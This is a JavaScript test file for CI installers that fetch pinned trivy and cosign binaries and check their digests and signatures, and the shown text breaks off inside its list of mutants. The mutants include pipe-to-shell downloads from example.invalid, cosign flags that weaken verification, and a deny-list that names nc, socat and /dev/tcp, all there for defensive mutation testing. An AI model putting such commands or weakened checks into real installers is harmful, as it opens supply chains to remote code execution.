/**
 * Structural and behavioural tests of the verified tool installers (Task 002-27a, TC-UNIT-02,
 * TC-E2E-01, AC-2.2): `scripts/install-cosign.sh`, `scripts/install-trivy.sh`, `ci/tools.sha256`.
 *
 * The scripts run in CI only (they fetch linux binaries). Here they are (a) parsed the way bash
 * reads them (continuations, quotes, comments, heredocs) and (b) run on the host against a fake
 * `curl` (serves local fixtures) and a fake `cosign`, so the digest, signature and listing
 * branches really execute. Each mutant of a script must produce at least one defect.
 * TC-E2E-01 uses the real network and is opt-in: `INGUARD_TEST_NETWORK=1` (the Task 002-27b scan job
 * sets it); otherwise it is skipped with an explicit reason.
 */
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

const REPO = path.resolve(fileURLToPath(new URL('../..', import.meta.url)));
const read = (rel) => fs.readFileSync(path.join(REPO, rel), 'utf8');
const TRIVY_SRC = read('scripts/install-trivy.sh');
const COSIGN_SRC = read('scripts/install-cosign.sh');
const TOOLS = read('ci/tools.sha256');

const TARBALL = 'trivy_0.76.2_Linux-64bit.tar.gz';
const CHECKSUMS = 'trivy_0.76.2_checksums.txt';
const COSIGN_ASSET = 'cosign-linux-amd64';
const PINNED = {
  [TARBALL]: 'bc0fc726e017b8927a62b2d3531d7a84ee01769daf5c99ed866dced54089fdbf',
  [CHECKSUMS]: '802e4ac1418ed967cd3c4b901f4f71ca00b7363ede67778665a22d9f13f58c83',
  [COSIGN_ASSET]: '318a99ade4156a0c4113aa983b46c0a0830fa7896a096c63121ee47b610a94c6',
};
const ISSUER = 'https://token.actions.githubusercontent.com';

/**
 * Logical commands as bash reads the script: `\` continuations joined, newlines inside quotes
 * kept in the same command, `$'...'` strings (backslash escapes) kept whole, `#` comments (word
 * start, outside quotes) removed. Heredocs are not supported and rejected by the callers (`<<`).
 */
export function bashCommands(src) {
  const cmds = [];
  let cur = '';
  let quote = null;
  for (let i = 0; i < src.length; i++) {
    const c = src[i];
    if (quote === "'") {
      cur += c;
      if (c === "'") quote = null;
    } else if (quote === "$'") {
      cur += c;
      if (c === '\\' && i + 1 < src.length) cur += src[++i];
      else if (c === "'") quote = null;
    } else if (quote === '"') {
      cur += c;
      if (c === '\\' && i + 1 < src.length) cur += src[++i];
      else if (c === '"') quote = null;
    } else if (c === '\\' && src[i + 1] === '\n') {
      i++;
    } else if (c === '\\' && i + 1 < src.length) {
      cur += c + src[++i];
    } else if (c === '$' && src[i + 1] === "'") {
      quote = "$'";
      cur += "$'";
      i++;
    } else if (c === "'" || c === '"') {
      quote = c;
      cur += c;
    } else if (c === '#' && (cur === '' || /\s$/.test(cur) || /[;&|(]$/.test(cur))) {
      while (i < src.length && src[i] !== '\n') i++;
      i--;
    } else if (c === '\n') {
      if (cur.trim() !== '') cmds.push(cur.trim());
      cur = '';
    } else {
      cur += c;
    }
  }
  assert.equal(quote, null, 'unterminated quote');
  if (cur.trim() !== '') cmds.push(cur.trim());
  return cmds;
}

const norm = (c) => c.replace(/\s+/g, ' ');
const CURL_FLAGS = "-q --fail --silent --show-error --location --proto '=https' --tlsv1.2 --retry 3 --retry-all-errors --connect-timeout 20 --max-time 300";
const VERIFY_BLOB = '"$cosign_run" verify-blob --bundle "$work/$BUNDLE" --certificate-identity "$IDENTITY" --certificate-oidc-issuer "$ISSUER" "$work/$CHECKSUMS"';
const EXPECTED_CURL = {
  cosign: `curl ${CURL_FLAGS} --output "$work/$ASSET" "$URL"`,
  trivy: `curl ${CURL_FLAGS} --output "$work/$f" "\${BASE}/\${f}"`,
};
const ALLOWED_FUNCTIONS = { cosign: ['sha256_of', 'pinned_digest'], trivy: ['sha256_of', 'pinned_digest', 'fail'] };
const OTHER_DOWNLOADERS = /(^|[^\w.-])(wget|python3?|perl|ruby|node|nc|ncat|socat|ftp|tftp|scp|rsync|git|aria2c|openssl|gh)([^\w.-]|$)|\/dev\/(tcp|udp)\//;

/** Structural defects of an installer source (empty = ok). `kind` is 'trivy' or 'cosign'. */
export function structuralDefects(src, kind) {
  const d = [];
  const raw = src;
  const cmds = bashCommands(src).map(norm);
  const has = (re) => cmds.some((c) => re.test(c));
  if (/<<-?\s*['"]?\w/.test(raw)) d.push('heredoc is not supported by this checker');
  for (const w of ['latest', 'trivy-action', 'setup-trivy', 'v0.69.4', 'v0.69.5', 'v0.69.6', '0.69.4', '0.69.5', '0.69.6']) {
    if (raw.includes(w)) d.push(`forbidden word ${w}`);
  }
  // cosign flags that weaken or redirect verification, anywhere in the file (also in comments)
  for (const w of ['--insecure', '--trusted-root', '-regexp', '--offline', '--private-infrastructure', '--signing-config', '--use-signed-timestamps=false']) {
    if (raw.includes(w)) d.push(`forbidden verification flag ${w}`);
  }
  if (cmds.some((c) => /\|\s*(\S*\/)?(env\s+(-\S+\s+|\S+=\S+\s+)*)?(sudo\s+)?(ba|z|da|k|c|tc|fi)?sh\b/.test(c))) d.push('command piped into a shell');
  const unquoted = (c) => c.replace(/'[^']*'|"(?:[^"\\]|\\.)*"/g, '""');
  if (cmds.some((c) => /(^|[^\s=])(''|"")/.test(c) || /(^|[^\\])\\[A-Za-z]/.test(unquoted(c)) || /\$\(\s*(printf|echo)\b/.test(c))) d.push('command word split by quotes, a backslash or a command substitution');
  if (cmds.some((c) => /<\(|>\(|`/.test(c))) d.push('process substitution or backticks');
  if (cmds.some((c) => /(^|[\s;&|(])(eval|source|alias|export|exec)\s/.test(c) || /(^|[\s;&|(])\.\s/.test(c) || /\b(sh|bash)\s+-c\b/.test(c))) d.push('eval / source / alias / export / exec / sh -c');
  if (cmds.some((c) => /(^|[\s;&|(])PATH=/.test(c))) d.push('PATH assignment');
  if (cmds.some((c) => /^set\s/.test(c.replace(/["']/g, '')) && /\s\+/.test(c.replace(/["']/g, '')))) d.push('set +e / +u / +o');
  if (cmds.some((c) => /^shopt\s/.test(c) || /\btrap\b/.test(c) && !/^trap 'rm -rf "\$work"' EXIT$/.test(c))) d.push('shopt or an extra trap');
  if (cmds.some((c) => /\|\|\s*(\S*\/)?(true|false|:|exit\s+0|return\s+0)\s*(;|&|\||$)/.test(c))) d.push('|| true (or similar) hides a failure');
  if (cmds.some((c) => /\|\|\s*(\S*\/)?(true|:)\b/.test(c))) d.push('|| true (or similar) hides a failure');
  const fns = cmds.map((c) => /^(?:function\s+)?([A-Za-z_][\w-]*)\s*\(\)/.exec(c)?.[1] ?? /^function\s+([A-Za-z_][\w-]*)/.exec(c)?.[1]).filter(Boolean);
  if (fns.slice().sort().join() !== ALLOWED_FUNCTIONS[kind].slice().sort().join()) d.push(`unexpected shell functions: ${fns.join(',')}`);
  if (!has(/^set -euo pipefail$/)) d.push('missing set -euo pipefail');
  if (!has(/^trap 'rm -rf "\$work"' EXIT$/)) d.push('missing temp cleanup trap');
  if (!has(/^here="\$\(CDPATH='' cd -- "\$\(dirname "\$\{BASH_SOURCE\[0\]\}"\)" >\/dev\/null && pwd\)"$/)) d.push('here= is not CDPATH-safe');
  if (!has(/^digests="\$\{INGUARD_TOOLS_SHA256:-\$here\/\.\.\/ci\/tools\.sha256\}"$/)) d.push('default digest path is not ci/tools.sha256 next to the script');
  const downloaders = cmds.filter((c) => /(^|[^\w.-])curl(\s|$)/.test(c) || OTHER_DOWNLOADERS.test(c));
  if (downloaders.length !== 1 || downloaders[0] !== EXPECTED_CURL[kind]) d.push(`the only downloader must be exactly: ${EXPECTED_CURL[kind]} (got ${JSON.stringify(downloaders)})`);
  for (const c of cmds) {
    if (/(^|\s)curl\s/.test(c) && /\s(-[A-Za-z]*k[A-Za-z]*|--insecure)(\s|$)/.test(c)) d.push('curl -k / --insecure');
  }
  if (kind === 'cosign') {
    if (!has(/^VERSION="3\.1\.6"$/)) d.push('cosign VERSION is not pinned to 3.1.6');
    if (!has(/^ASSET="cosign-linux-amd64"$/)) d.push('cosign ASSET not pinned');
    if (!has(/^URL="https:\/\/github\.com\/sigstore\/cosign\/releases\/download\/v\$\{VERSION\}\/\$\{ASSET\}"$/)) d.push('cosign URL not pinned to the tag');
    if (!has(/^if \[ "\$got" != "\$want" \]; then$/)) d.push('missing digest comparison branch');
    const iCmp = cmds.findIndex((c) => /^if \[ "\$got" != "\$want" \]; then$/.test(c));
    if (iCmp >= 0 && !(cmds[iCmp + 1]?.startsWith('echo') && cmds[iCmp + 2] === 'exit 1' && cmds[iCmp + 3] === 'fi')) d.push('digest mismatch branch does not exit 1');
    const iInstall = cmds.findIndex((c) => /^install -m 0755\b/.test(c));
    if (iInstall < 0 || iCmp < 0 || iInstall < iCmp) d.push('install must come after the digest comparison');
  } else {
    if (!has(/^VERSION="0\.76\.2"$/)) d.push('trivy VERSION is not pinned to 0.76.2');
    if (!has(/^TARBALL="trivy_\$\{VERSION\}_Linux-64bit\.tar\.gz"$/)) d.push('TARBALL not pinned');
    if (!has(/^COSIGN_ASSET="cosign-linux-amd64"$/)) d.push('COSIGN_ASSET not pinned');
    if (!has(/^BASE="https:\/\/github\.com\/aquasecurity\/trivy\/releases\/download\/v\$\{VERSION\}"$/)) d.push('BASE not pinned to the tag');
    if (!has(/^IDENTITY="https:\/\/github\.com\/aquasecurity\/trivy\/\.github\/workflows\/[A-Za-z0-9._-]+@refs\/tags\/v\$\{VERSION\}"$/)) d.push('IDENTITY not pinned to the tag');
    if (!has(new RegExp(`^ISSUER="${ISSUER.replace(/\./g, '\\.')}"$`))) d.push('ISSUER not the GitHub Actions issuer');
    const verify = cmds.filter((c) => /\bverify-blob\b/.test(c));
    if (verify.length !== 1) d.push(`expected one verify-blob command, got ${verify.length}`);
    for (const v of verify) {
      if (v !== `${VERIFY_BLOB} || fail "cosign verify-blob failed for \${CHECKSUMS}"`) d.push('verify-blob must be exactly the pinned argument list, run at the top level, failing the script');
    }
    if (cmds.some((c) => /^(if|while|until|for|case)\b/.test(c) && /\bverify-blob\b/.test(c))) d.push('verify-blob inside a conditional or loop');
    for (const needle of [
      '[ -x "$cosign" ] || fail ',
      '[ "$got_tar" = "$want_tar" ] || fail ',
      '[ "$got_sums" = "$want_sums" ] || fail ',
      '{ [ -f "$cosign" ] && install -m 0700 "$cosign" "$cosign_run" && [ "$(sha256_of "$cosign_run")" = "$want_cosign" ]; } || fail ',
      '[ "$listed" = "$got_tar" ] || fail ',
    ]) if (!cmds.some((c) => c.startsWith(needle))) d.push(`missing guard ${needle}`);
    const order = (re) => cmds.findIndex((c) => re.test(c));
    const iCosignGuard = order(/^\[ -x "\$cosign" \]/);
    const iCurl = order(/(^|\s)curl\s/);
    const iVerify = order(/\bverify-blob\b/);
    const iCosignHash = order(/^\{ \[ -f "\$cosign" \]/);
    const iTar = order(/^tar /);
    const iCmpTar = order(/^\[ "\$got_tar" = "\$want_tar" \]/);
    const iCmpSums = order(/^\[ "\$got_sums" = "\$want_sums" \]/);
    const iListed = order(/^\[ "\$listed" = "\$got_tar" \]/);
    if (!(iCosignGuard >= 0 && iCosignGuard < iCurl)) d.push('cosign presence must be checked before any download');
    if (!(iCurl >= 0 && iCurl < iCmpTar && iCurl < iCmpSums)) d.push('digest compare must follow the download');
    if (!(iCmpTar < iCosignHash && iCmpSums < iCosignHash && iCosignHash === iVerify - 1)) d.push('cosign re-hash must follow the tarball and checksum digest compare and sit directly before verify-blob');
    if (!(iVerify < iListed && iListed < iTar)) d.push('order must be verify-blob, listing check, extraction');
    if (!has(/^cosign_run="\$work\/cosign"$/)) d.push('cosign must run from a private copy in the 0700 temp dir');
    if (!has(/^tar -xzf "\$work\/\$TARBALL" -C "\$work\/x" trivy$/)) d.push('extraction must name only the trivy member');
    if (!has(/^install -m 0755 "\$work\/x\/trivy" "\$dest\/trivy"$/)) d.push('trivy must be installed from the extracted trivy member');
  }
  return d;
}

// ---- behavioural harness -------------------------------------------------------------------

const sha = (buf) => crypto.createHash('sha256').update(buf).digest('hex');
const tmp = (p) => fs.mkdtempSync(path.join(os.tmpdir(), p));

const FAKE_CURL = `#!/bin/bash
echo "$*" >> "$FAKE_LOG/curl-args.log"
out=''; url=''
while [ $# -gt 0 ]; do
  case "$1" in
    --output) out="$2"; shift ;;
    https://*) url="$1" ;;
  esac
  shift
done
echo "$url" >> "$FAKE_LOG/curl.log"
cp "$FAKE_FIXTURES/$(basename "$url")" "$out"
`;
const FAKE_COSIGN = `#!/bin/bash
printf '%s\\n' "$@" >> "$FAKE_LOG/cosign.log"
exit "\${FAKE_COSIGN_RC:-0}"
`;
const TRIVY_BYTES = '#!/bin/sh\necho fake-trivy\n';
const COSIGN_BYTES = '#!/bin/sh\necho fake-cosign\n';
const MIN_TOOLS = ['bash', 'env', 'cat', 'cut', 'awk', 'grep', 'mktemp', 'rm', 'install', 'tar', 'dirname', 'mkdir', 'cp', 'basename', 'gzip', 'gunzip', 'sed', 'head', 'tr', 'uname'];

function which(name) {
  for (const dir of (process.env.PATH ?? '').split(path.delimiter)) {
    const p = path.join(dir, name);
    if (dir && fs.existsSync(p)) return p;
  }
  return null;
}

function makeWorld({ noSha256sum = false } = {}) {
  const root = tmp('inguard-tools-');
  const fx = path.join(root, 'fixtures');
  const bin = path.join(root, 'bin');
  const log = path.join(root, 'log');
  for (const d of [fx, bin, log]) fs.mkdirSync(d);
  fs.writeFileSync(path.join(bin, 'curl'), FAKE_CURL, { mode: 0o755 });
  // every run uses a minimal PATH (symlinks to the tools the scripts need plus the fakes), never the host curl
  const tools = path.join(root, 'tools');
  fs.mkdirSync(tools);
  for (const t of [...MIN_TOOLS, ...(noSha256sum ? [] : ['sha256sum'])]) {
    const real = which(t);
    if (real) fs.symlinkSync(real, path.join(tools, t));
  }
  if (noSha256sum || !which('sha256sum')) {
    // `shasum` through a logging wrapper (the fallback path)
    const realShasum = which('shasum');
    assert.ok(realShasum, 'shasum is needed when sha256sum is absent');
    fs.writeFileSync(path.join(bin, 'shasum'), `#!/bin/bash\necho "$*" >> "$FAKE_LOG/shasum.log"\nexec ${JSON.stringify(realShasum)} "$@"\n`, { mode: 0o755 });
  }
  const pathVar = `${bin}:${tools}`;
  const stage = path.join(root, 'stage');
  fs.mkdirSync(stage);
  fs.writeFileSync(path.join(stage, 'trivy'), TRIVY_BYTES, { mode: 0o755 });
  fs.writeFileSync(path.join(stage, 'LICENSE'), 'x\n');
  const tar = spawnSync('tar', ['-czf', path.join(fx, TARBALL), '-C', stage, 'trivy', 'LICENSE']);
  assert.equal(tar.status, 0);
  fs.writeFileSync(path.join(fx, `${CHECKSUMS}.sigstore.json`), '{}\n');
  fs.writeFileSync(path.join(fx, COSIGN_ASSET), COSIGN_BYTES);
  return { root, fx, bin, log, pathVar };
}

/**
 * Run an installer source. `opts`: tarballDigest / checksumsDigest / cosignDigest (flip a digest),
 * listedDigest, cosignRc, noCosign, staleCosign (a different executable), cosignDir (a directory),
 * defaultDigests (no INGUARD_TOOLS_SHA256: the script reads <root>/ci/tools.sha256), noSha256sum.
 */
function run(kind, src, opts = {}) {
  const w = makeWorld(opts);
  const scripts = path.join(w.root, 'scripts');
  fs.mkdirSync(scripts);
  fs.mkdirSync(path.join(w.root, 'ci'));
  fs.writeFileSync(path.join(scripts, 'installer.sh'), src, { mode: 0o755 });
  const dest = path.join(w.root, 'dest');
  fs.mkdirSync(dest);
  const tarSha = sha(fs.readFileSync(path.join(w.fx, TARBALL)));
  fs.writeFileSync(path.join(w.fx, CHECKSUMS), `${opts.listedDigest ?? tarSha}  ${TARBALL}\n${'0'.repeat(64)}  other.deb\n`);
  const sumsSha = sha(fs.readFileSync(path.join(w.fx, CHECKSUMS)));
  const cosignSha = sha(kind === 'cosign' ? COSIGN_BYTES : FAKE_COSIGN);
  const flip = (h) => (h[0] === '0' ? '1' : '0') + h.slice(1);
  const digestFile = opts.defaultDigests ? path.join(w.root, 'ci', 'tools.sha256') : path.join(w.root, 'tools.sha256');
  fs.writeFileSync(digestFile, [
    `${opts.tarballDigest ? flip(tarSha) : tarSha}  ${TARBALL}`,
    `${opts.checksumsDigest ? flip(sumsSha) : sumsSha}  ${CHECKSUMS}`,
    `${opts.cosignDigest ? flip(cosignSha) : cosignSha}  ${COSIGN_ASSET}`,
  ].join('\n') + '\n');
  if (kind === 'trivy' && opts.cosignDir) fs.mkdirSync(path.join(dest, 'cosign'));
  else if (kind === 'trivy' && opts.staleCosign) fs.writeFileSync(path.join(dest, 'cosign'), '#!/bin/bash\nexit 0\n', { mode: 0o755 });
  else if (kind === 'trivy' && !opts.noCosign) fs.writeFileSync(path.join(dest, 'cosign'), FAKE_COSIGN, { mode: 0o755 });
  const env = {
    PATH: w.pathVar,
    HOME: w.root,
    FAKE_LOG: w.log,
    FAKE_FIXTURES: w.fx,
    FAKE_COSIGN_RC: String(opts.cosignRc ?? 0),
  };
  if (!opts.defaultDigests) env.INGUARD_TOOLS_SHA256 = digestFile;
  const r = spawnSync(which('bash') ?? 'bash', [path.join(scripts, 'installer.sh'), dest], { encoding: 'utf8', env });
  const slurp = (n) => (fs.existsSync(path.join(w.log, n)) ? fs.readFileSync(path.join(w.log, n), 'utf8') : '');
  const bytesOf = (f) => (fs.existsSync(f) && fs.statSync(f).isFile() ? fs.readFileSync(f, 'utf8') : null);
  return {
    status: r.status,
    stderr: r.stderr,
    curl: slurp('curl.log'),
    curlArgs: slurp('curl-args.log'),
    cosign: slurp('cosign.log'),
    shasumLog: slurp('shasum.log'),
    dest,
    hasTrivy: fs.existsSync(path.join(dest, 'trivy')),
    trivyBytes: bytesOf(path.join(dest, 'trivy')),
    cosignBytes: bytesOf(path.join(dest, 'cosign')),
    destCosign: path.join(dest, 'cosign'),
    root: w.root,
  };
}
const done = (r) => fs.rmSync(r.root, { recursive: true, force: true });

/** Behavioural defects of an installer source (empty = ok). */
export function behaviourDefects(kind, src) {
  const d = [];
  const expect = (cond, msg) => { if (!cond) d.push(msg); };
  const goodCosign = (label, r) => {
    expect(r.status === 0, `${label}: exits 0 (got ${r.status}: ${r.stderr})`);
    expect(r.cosignBytes === COSIGN_BYTES, `${label}: installed cosign equals the downloaded binary`);
    expect(fs.existsSync(r.destCosign) && (fs.statSync(r.destCosign).mode & 0o111) !== 0, `${label}: cosign is executable`);
    expect(/\/sigstore\/cosign\/releases\/download\/v3\.1\.6\/cosign-linux-amd64\n$/.test(r.curl), `${label}: downloads the pinned URL`);
    expect(/^-q /.test(r.curlArgs) && /--max-time 300/.test(r.curlArgs) && /--connect-timeout 20/.test(r.curlArgs), `${label}: curl ignores curlrc and is time-bounded`);
  };
  const goodTrivy = (label, r) => {
    expect(r.status === 0, `${label}: exits 0 (got ${r.status}: ${r.stderr})`);
    expect(r.trivyBytes === TRIVY_BYTES, `${label}: installed trivy equals the tarball member trivy`);
    const urls = r.curl.split('\n').filter(Boolean);
    expect(urls.length === 3 && urls.every((u) => u.startsWith('https://github.com/aquasecurity/trivy/releases/download/v0.76.2/')), `${label}: downloads tarball, checksums, bundle from the pinned tag`);
    expect(r.curlArgs.split('\n').filter(Boolean).every((l) => /^-q /.test(l) && /--max-time 300/.test(l)), `${label}: curl ignores curlrc and is time-bounded`);
    const argv = r.cosign.split('\n').filter(Boolean);
    const [verb, f1, bundle, f2, ident, f3, issuer, blob] = argv;
    expect(argv.length === 8 && verb === 'verify-blob' && f1 === '--bundle' && f2 === '--certificate-identity' && f3 === '--certificate-oidc-issuer', `${label}: cosign argv has exactly the pinned shape (${JSON.stringify(argv)})`);
    expect(ident === 'https://github.com/aquasecurity/trivy/.github/workflows/reusable-release.yaml@refs/tags/v0.76.2' && issuer === ISSUER, `${label}: cosign identity and issuer`);
    expect(path.basename(bundle ?? '') === `${CHECKSUMS}.sigstore.json` && path.basename(blob ?? '') === CHECKSUMS && path.dirname(bundle ?? 'a') === path.dirname(blob ?? 'b'), `${label}: cosign verifies the checksum file with its bundle`);
  };
  if (kind === 'cosign') {
    for (const [label, opts] of [['good', {}], ['default digest path', { defaultDigests: true }], ['shasum fallback', { noSha256sum: true }]]) {
      const r = run('cosign', src, opts);
      goodCosign(label, r);
      if (opts.noSha256sum) expect(r.shasumLog !== '', `${label}: shasum was used`);
      done(r);
    }
    const bad = run('cosign', src, { cosignDigest: true });
    expect(bad.status !== 0, 'cosign digest mismatch exits non-zero');
    expect(!fs.existsSync(bad.destCosign), 'cosign digest mismatch leaves no cosign');
    expect(/sha256 mismatch/.test(bad.stderr), 'cosign digest mismatch is reported');
    done(bad);
    return d;
  }
  for (const [label, opts] of [['good', {}], ['default digest path', { defaultDigests: true }], ['shasum fallback', { noSha256sum: true }]]) {
    const r = run('trivy', src, opts);
    goodTrivy(label, r);
    if (opts.noSha256sum) expect(r.shasumLog !== '', `${label}: shasum was used`);
    done(r);
  }
  for (const [label, opts, msg, cosignNotRun] of [
    ['tarball digest changed', { tarballDigest: true }, /sha256 mismatch for trivy_0\.76\.2_Linux-64bit\.tar\.gz/, true],
    ['checksum-file digest changed', { checksumsDigest: true }, /sha256 mismatch for trivy_0\.76\.2_checksums\.txt/, true],
    ['cosign verification fails', { cosignRc: 1 }, /cosign verify-blob failed/, false],
    ['tarball not listed in the verified checksum file', { listedDigest: '1'.repeat(64) }, /not listed/, false],
    ['cosign binary is not the pinned one', { staleCosign: true }, /not the pinned cosign/, true],
    ['cosign pinned digest changed', { cosignDigest: true }, /not the pinned cosign/, true],
    ['cosign is a directory', { cosignDir: true }, /not the pinned cosign/, true],
  ]) {
    const r = run('trivy', src, opts);
    expect(r.status !== 0, `${label}: exits non-zero`);
    expect(!r.hasTrivy, `${label}: no trivy installed`);
    expect(msg.test(r.stderr), `${label}: reported (${r.stderr.trim()})`);
    if (cosignNotRun) expect(r.cosign === '', `${label}: cosign not reached`);
    done(r);
  }
  const nc = run('trivy', src, { noCosign: true });
  expect(nc.status !== 0, 'missing cosign: exits non-zero');
  expect(nc.curl === '', 'missing cosign: nothing downloaded');
  done(nc);
  return d;
}

// A source with structural defects is not executed (a mutant may contain a download or a pipe into a shell).
const defects = (kind, src) => {
  const structural = structuralDefects(src, kind);
  return structural.length > 0 ? structural : behaviourDefects(kind, src);
};

// ---- tests ---------------------------------------------------------------------------------

test('TC-UNIT-02: ci/tools.sha256 holds exactly the three pinned 64-hex lines', () => {
  const lines = TOOLS.split('\n').filter((l) => l !== '');
  assert.equal(lines.length, 3);
  assert.ok(TOOLS.endsWith('\n'));
  for (const l of lines) assert.match(l, /^[0-9a-f]{64} {2}\S+$/);
  assert.deepEqual(Object.fromEntries(lines.map((l) => l.split('  ').reverse())), PINNED);
});

test('TC-UNIT-02: both installers pass the structural and behavioural checks', () => {
  assert.deepEqual(structuralDefects(TRIVY_SRC, 'trivy'), []);
  assert.deepEqual(structuralDefects(COSIGN_SRC, 'cosign'), []);
  assert.deepEqual(behaviourDefects('trivy', TRIVY_SRC), []);
  assert.deepEqual(behaviourDefects('cosign', COSIGN_SRC), []);
});

test('TC-UNIT-02: no latest, curl | sh, trivy-action, setup-trivy, excluded releases; verify-blob with the issuer', () => {
  for (const [name, src] of [['trivy', TRIVY_SRC], ['cosign', COSIGN_SRC]]) {
    for (const w of ['latest', 'trivy-action', 'setup-trivy', 'v0.69.4', 'v0.69.5', 'v0.69.6']) assert.ok(!src.includes(w), `${name}: ${w}`);
    assert.ok(!/curl[^\n]*\|\s*(ba)?sh/.test(src), name);
  }
  assert.match(TRIVY_SRC, /cosign_run" verify-blob /);
  assert.match(TRIVY_SRC, /--certificate-oidc-issuer/);
  assert.ok(fs.statSync(path.join(REPO, 'scripts/install-trivy.sh')).mode & 0o111);
  assert.ok(fs.statSync(path.join(REPO, 'scripts/install-cosign.sh')).mode & 0o111);
});

test('bashCommands reads continuations, quotes and comments the way bash does', () => {
  const src = 'a b \\\n  c # x\n# whole\nd "multi\nline # not a comment" e\nf \'q # x\' g\ncurl x | sh\n';
  assert.deepEqual(bashCommands(src), ['a b   c', 'd "multi\nline # not a comment" e', "f 'q # x' g", 'curl x | sh']);
  assert.deepEqual(bashCommands("x=$'a\\'b # c'\ny # z\n"), ["x=$'a\\'b # c'", 'y']);
});

/** [label, kind, mutate(src)]; each mutant must change the source and produce a defect. */
const sub = (from, to) => (s) => {
  assert.ok(s.includes(from), `mutation anchor missing: ${from}`);
  return s.replace(from, to);
};
const MUTANTS = [
  ['trivy: version changed', 'trivy', sub('VERSION="0.76.2"', 'VERSION="0.76.3"')],
  ['trivy: unpinned latest', 'trivy', sub('VERSION="0.76.2"', 'VERSION="latest"')],
  ['trivy: excluded release referenced', 'trivy', (s) => `${s}\n# fallback v0.69.4\n`],
  ['trivy: verify-blob line dropped', 'trivy', sub(/"\$cosign_run" verify-blob[^\n]*\n/.exec(TRIVY_SRC)[0], '')],
  ['trivy: verify-blob without issuer', 'trivy', sub(' --certificate-oidc-issuer "$ISSUER"', '')],
  ['trivy: verify-blob without identity', 'trivy', sub(' --certificate-identity "$IDENTITY"', '')],
  ['trivy: verify-blob hidden by || true', 'trivy', sub('|| fail "cosign verify-blob failed for ${CHECKSUMS}"', '|| true')],
  ['trivy: verify-blob skipped by if false', 'trivy', sub('"$cosign_run" verify-blob', 'if false; then "$cosign_run" verify-blob') ],
  ['trivy: set +e before verify', 'trivy', sub('# 2. a private copy', 'set +e\n# 2. a private copy')],
  ['trivy: set -e dropped', 'trivy', sub('set -euo pipefail', 'set -uo pipefail')],
  ['trivy: tarball digest compare dropped', 'trivy', sub('[ "$got_tar" = "$want_tar" ] || fail "sha256 mismatch for ${TARBALL}: got ${got_tar}, want ${want_tar}"', ':')],
  ['trivy: tarball digest compare hidden by || true', 'trivy', sub('[ "$got_tar" = "$want_tar" ] || fail "sha256 mismatch for ${TARBALL}: got ${got_tar}, want ${want_tar}"', '[ "$got_tar" = "$want_tar" ] || true')],
  ['trivy: checksum-file digest compare dropped', 'trivy', sub('[ "$got_sums" = "$want_sums" ] || fail "sha256 mismatch for ${CHECKSUMS}: got ${got_sums}, want ${want_sums}"', ':')],
  ['trivy: listing check dropped', 'trivy', sub('[ "$listed" = "$got_tar" ] || fail "${TARBALL} digest is not listed in the verified ${CHECKSUMS}"', ':')],
  ['trivy: cosign presence check dropped', 'trivy', sub('[ -x "$cosign" ] || fail "missing executable ${cosign}; run install-cosign.sh first"', ':')],
  ['trivy: pinned digest ignored (digest read from the download)', 'trivy', sub('want_tar="$(pinned_digest "$TARBALL")"', 'want_tar="$(sha256_of "$work/$TARBALL" 2>/dev/null || true)"')],
  ['trivy: curl piped into a shell', 'trivy', sub('tar -xzf', 'curl -fsSL https://example.invalid/i.sh | sh\ntar -xzf')],
  ['trivy: plain http download', 'trivy', sub("--proto '=https' ", '')],
  ['trivy: extraction before the signature check', 'trivy', sub('# 1. both downloads', 'tar -xzf "$work/$TARBALL" -C "$work/x" trivy\n# 1. both downloads')],
  ['cosign: version changed', 'cosign', sub('VERSION="3.1.6"', 'VERSION="3.1.7"')],
  ['cosign: unpinned latest', 'cosign', sub('VERSION="3.1.6"', 'VERSION="latest"')],
  ['cosign: digest compare dropped', 'cosign', sub('if [ "$got" != "$want" ]; then', 'if false; then')],
  ['cosign: mismatch branch does not exit', 'cosign', sub('  exit 1\nfi\n\nmkdir', '  true\nfi\n\nmkdir')],
  ['cosign: set -e dropped and mismatch hidden', 'cosign', sub('set -euo pipefail', 'set +e')],
  ['cosign: curl piped into a shell', 'cosign', sub('mkdir -p "$dest"', 'curl -fsSL https://example.invalid/i.sh | bash\nmkdir -p "$dest"')],
  ['cosign: install before the digest check', 'cosign', sub('got="$(sha256_of', 'install -m 0755 "$work/$ASSET" "$dest/cosign"\ngot="$(sha256_of')],
  // M-2: weakened or redirected verification (reviewer B1-B4)
  ['trivy B1: --trusted-root inserted', 'trivy', sub(' --bundle "$work/$BUNDLE"', ' --bundle "$work/$BUNDLE" --trusted-root /tmp/evil.json')],
  ['trivy B2: --insecure-ignore-tlog=true', 'trivy', sub(' --bundle "$work/$BUNDLE"', ' --bundle "$work/$BUNDLE" --insecure-ignore-tlog=true')],
  ['trivy B3: --insecure-ignore-sct=true', 'trivy', sub(' --bundle "$work/$BUNDLE"', ' --bundle "$work/$BUNDLE" --insecure-ignore-sct=true')],
  ['trivy B4: --certificate-identity-regexp .*', 'trivy', sub(' --bundle "$work/$BUNDLE"', " --bundle \"$work/$BUNDLE\" --certificate-identity-regexp '.*'")],
  ['trivy: --offline', 'trivy', sub(' --bundle "$work/$BUNDLE"', ' --bundle "$work/$BUNDLE" --offline')],
  ['trivy: --private-infrastructure', 'trivy', sub(' --bundle "$work/$BUNDLE"', ' --bundle "$work/$BUNDLE" --private-infrastructure')],
  ['trivy: verifies another file than the checksum file', 'trivy', sub('--certificate-oidc-issuer "$ISSUER" "$work/$CHECKSUMS"', '--certificate-oidc-issuer "$ISSUER" "$work/$TARBALL"')],
  // m-1: structural bypasses
  ['trivy: wget | /bin/sh', 'trivy', sub('# 4. extract', 'wget -qO- https://example.invalid/i.sh | /bin/sh\n# 4. extract')],
  ['trivy: wget | env bash', 'trivy', sub('# 4. extract', 'wget -qO- https://example.invalid/i.sh | env bash\n# 4. extract')],
  ['trivy: second curl | /bin/sh', 'trivy', sub('# 4. extract', 'curl -fsSL https://example.invalid/i.sh | /bin/sh\n# 4. extract')],
  ['trivy: . <(wget ...)', 'trivy', sub('# 4. extract', '. <(wget -qO- https://example.invalid/i.sh)\n# 4. extract')],
  ['trivy: python3 urllib download', 'trivy', sub('# 4. extract', 'python3 -c "import urllib.request as u,sys; u.urlretrieve(sys.argv[1], sys.argv[2])" https://example.invalid/t.tgz "$work/$TARBALL"\n# 4. extract')],
  ['trivy: `|| true;`', 'trivy', sub('# 4. extract', 'false || true;\n# 4. extract')],
